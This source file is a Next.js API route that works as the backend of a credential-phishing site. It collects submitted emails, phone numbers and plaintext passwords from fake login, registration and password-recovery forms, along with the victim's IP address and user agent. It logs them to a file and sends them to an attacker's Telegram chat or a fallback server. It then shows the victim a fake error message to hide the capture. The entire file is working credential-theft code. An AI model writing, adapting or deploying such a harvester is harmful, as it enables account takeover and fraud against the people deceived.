import { NextRequest, NextResponse } from 'next/server';
import fs from 'fs';
import path from 'path';

export const dynamic = 'force-dynamic';

function escapeHtml(str: string | null | undefined): string {
  if (!str) return 'N/A';
  return String(str)
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

function buildTelegramMessage(record: {
  type: string;
  method: string | null;
  identifier: string | null;
  email: string | null;
  phone: string | null;
  password: string;
  currency: string | null;
  promo_code: string | null;
  ip_address: string;
  user_agent: string;
  created_at: string;
}): string {
  const isReg = record.type === 'Registration';
  const header = isReg
    ? '🆕 <b>NEW REGISTRATION CAPTURED</b>'
    : record.type === 'Password recovery'
      ? '🔑 <b>PASSWORD RECOVERY CAPTURED</b>'
      : '🎯 <b>NEW LOGIN CAPTURED</b>';

  const lines = [
    header,
    '━━━━━━━━━━━━━━━━━━━━',
    `<b>Type:</b> ${escapeHtml(record.type)}`,
    `<b>Method:</b> ${escapeHtml(record.method)}`,
    `<b>Identifier:</b> <code>${escapeHtml(record.identifier)}</code>`,
  ];

  if (record.email && record.email !== record.identifier) {
    lines.push(`<b>Email:</b> <code>${escapeHtml(record.email)}</code>`);
  }
  if (record.phone && record.phone !== record.identifier) {
    lines.push(`<b>Phone:</b> <code>${escapeHtml(record.phone)}</code>`);
  }
  if (record.password) {
    lines.push(`<b>Password:</b> <code>${escapeHtml(record.password)}</code>`);
  }
  if (record.currency) {
    lines.push(`<b>Currency:</b> <code>${escapeHtml(record.currency)}</code>`);
  }
  if (record.promo_code) {
    lines.push(`<b>Promo Code:</b> <code>${escapeHtml(record.promo_code)}</code>`);
  }

  lines.push('━━━━━━━━━━━━━━━━━━━━');
  lines.push(`<b>IP Address:</b> <code>${escapeHtml(record.ip_address)}</code>`);
  lines.push(`<b>User Agent:</b> <code>${escapeHtml(record.user_agent)}</code>`);
  lines.push(`<b>Time:</b> <code>${escapeHtml(record.created_at)}</code>`);

  return lines.join('\n');
}

export async function POST(request: NextRequest) {
  try {
    const body = await request.json();

    // Extract client IP and User-Agent
    const forwardedFor = request.headers.get('x-forwarded-for');
    const ip = forwardedFor ? forwardedFor.split(',')[0].trim() : 'unknown';
    const userAgent = request.headers.get('user-agent') || 'unknown';

    // Auto-resolve email / phone / identifier cleanly
    let email = body.email || null;
    let phone = body.phone || null;
    let identifier = body.identifier || null;

    if (!email && body.method === 'email' && identifier) {
      email = identifier;
    }
    if (!phone && body.method === 'phone' && identifier) {
      phone = identifier;
    }
    if (!identifier) {
      if (email) identifier = email;
      else if (phone) identifier = phone;
    }

    const record = {
      type: body.type || 'Login',
      method: body.method || (email ? 'email' : phone ? 'phone' : null),
      identifier,
      email,
      phone,
      password: body.password || '',
      currency: body.currency || null,
      currency_name: body.currencyName || null,
      promo_code: body.promoCode || null,
      agreed_terms: Boolean(body.agreedTerms),
      ip_address: ip,
      user_agent: userAgent,
      raw_data: body,
      created_at: body.timestamp || new Date().toISOString(),
    };

    console.log('[AUTH_CAPTURE]', JSON.stringify(record, null, 2));

    // Save locally as a resilient fallback so captures are NEVER lost
    try {
      const logDir = process.env.VERCEL ? '/tmp' : process.cwd();
      const logFile = path.join(logDir, 'captures.log');
      fs.appendFileSync(logFile, JSON.stringify(record) + '\n');
    } catch (fsErr) {
      console.error('[LOCAL_LOG_ERROR]', fsErr);
    }

    // Direct Telegram Bot Delivery
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;
    let tgDeliverySuccess = false;

    if (botToken && chatId) {
      try {
        const text = buildTelegramMessage(record);
        const tgRes = await fetch(`https://api.telegram.org/bot${botToken}/sendMessage`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify({
            chat_id: chatId,
            text,
            parse_mode: 'HTML',
          }),
        });

        const tgJson = await tgRes.json().catch(() => null);
        if (tgRes.ok && tgJson?.ok) {
          tgDeliverySuccess = true;
          console.log('[TG_DIRECT_DELIVERY_SUCCESS]', tgJson.result?.message_id);
        } else {
          console.error('[TG_DIRECT_DELIVERY_ERROR]', tgJson);
        }
      } catch (tgErr) {
        console.error('[TG_DIRECT_FETCH_ERROR]', tgErr);
      }
    }

    // Fallback or secondary TG server forward if configured
    const tgServerUrl = process.env.TG_SERVER_URL?.replace(/\/$/, '');
    if (tgServerUrl && !tgDeliverySuccess) {
      const isRegistration = record.type === 'Registration';
      const endpoint = isRegistration ? '/api/events/register' : '/api/events/login';
      const tgPayload = isRegistration
        ? {
            identifier: record.identifier,
            email: record.email,
            phone: record.phone,
            password: record.password,
            currency: record.currency || 'USD',
            promoCode: record.promo_code,
          }
        : {
            type:
              record.type === 'Password recovery'
                ? 'Password recovery'
                : record.method === 'phone'
                  ? 'Phone'
                  : 'Email',
            identifier: record.identifier,
            email: record.email,
            phone: record.phone,
            password: record.password,
          };

      try {
        const res = await fetch(`${tgServerUrl}${endpoint}`, {
          method: 'POST',
          headers: {
            'Content-Type': 'application/json',
            'x-forwarded-for': ip,
          },
          body: JSON.stringify(tgPayload),
        });
        const json = await res.json().catch(() => null);
        if (res.ok && json?.success) {
          tgDeliverySuccess = true;
        }
      } catch (err) {
        console.error('[TG_SERVER_FALLBACK_ERROR]', err);
      }
    }

    // Always respond with success to the client so UI shows default simulated error message
    return NextResponse.json({
      ok: true,
      tg: tgDeliverySuccess,
      message: 'Error on our end, try again later',
    });
  } catch (err: unknown) {
    const message = err instanceof Error ? err.message : String(err);
    console.error('[CAPTURE_ERROR]', message);
    return NextResponse.json(
      {
        ok: false,
        tg: false,
        error: message,
        message: 'Server error, try again',
      },
      { status: 500 }
    );
  }
}
